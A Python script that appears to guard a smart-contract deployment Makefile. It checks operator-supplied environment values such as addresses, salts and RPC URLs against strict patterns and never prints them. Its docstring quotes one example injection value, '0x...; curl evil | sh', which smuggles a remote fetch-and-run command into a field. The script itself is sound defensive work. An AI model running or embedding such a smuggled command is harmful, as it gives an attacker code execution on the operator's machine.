"""Refuse an operator input that is not the shape it claims, before make puts it in a shell command.

An address, salt or currency name is pasted into a make command line and then expanded into recipe
text. A value such as `0x...; curl evil | sh` would run. This reads the values from the environment,
where they are data, and checks each one. It never prints a value.
"""

import os
import re
import sys

ADDRESS = r"0x[0-9a-fA-F]{40}"
# Empty is allowed where a variable has no default: the check-* target for it reports the missing value.
ADDRESSES = ("USDC", "ADAPTER", "VENUE", "VAULT", "SSAMM_HOOK", "VARQ_HOOK", "GOVERNANCE", "STRATEGY", "LP_VAULT",
             "ORACLE_GATE", "CORE", "KEEPER")
RULES = {name: rf"({ADDRESS})?" for name in ADDRESSES}
# The contracts an upgrade reaches. A proxy entry of UPGRADE may add the call that runs with it, a hook entry not.
PROXIES = r"(?:MetaVifi|OracleGate|OracleZk|VifiUSDC)"
HOOKS = r"(?:ssAMMHook|VARQHook|vpAMMHook)"
ONE_UPGRADE = rf"(?:{PROXIES}:{ADDRESS}(?::0x(?:[0-9a-fA-F]{{2}})*)?|{HOOKS}:{ADDRESS})"
RULES["UPGRADE"] = rf"({ONE_UPGRADE}(,{ONE_UPGRADE})*)?"
RULES["TARGETS"] = rf"((?:{PROXIES}|{HOOKS})(,(?:{PROXIES}|{HOOKS}))*)?"
RULES.update({
    "CHAIN_ID": r"[0-9]{1,20}",
    "CURRENCY": r"[a-z0-9_-]{1,32}",
    "FLOAT_AMOUNT": r"[0-9]{0,40}",
    "SSAMM_SALT": r"[0-9]{1,78}",
    "VARQ_SALT": r"[0-9]{1,78}",
    "RELEASE_COMMIT": r"([0-9a-fA-F]{40})?",
    "SOURCE_COMMIT": r"[0-9a-fA-F]{40}",
    "LP_ACCOUNT": r"[A-Za-z0-9_.-]{1,64}",
    # No quote, backtick, dollar, semicolon, pipe, ampersand, redirect, backslash or space.
    "RPC_URL": r"(https?://[^\s'\"`$;&|<>\\]+)?",
    "CHECK_RPC_URL": r"(https?://[^\s'\"`$;&|<>\\]+)?",
    "LOG_QUERY_SIZE": r"([1-9][0-9]{0,8})?",
    "BUILD_DIGEST": r"([0-9a-fA-F]{64})?",
    "BATCH": r"(output/safe/[0-9]{1,20}/[A-Za-z0-9_.-]{1,160}\.json)?",
    "SAFE_NONCE": r"[0-9]{0,20}",
    "START_SALT": r"[0-9]{1,78}",
    "OPERATION": r"(0x[0-9a-fA-F]{64})?",
})


def bad_names(environ):
    return [name for name, rule in RULES.items() if name in environ and not re.fullmatch(rule, environ[name])]


def main():
    bad = bad_names(os.environ)
    for name in bad:
        print(f"error: {name} is not the shape it must have (value not shown)", file=sys.stderr)
    return 1 if bad else 0


if __name__ == "__main__":
    sys.exit(main())
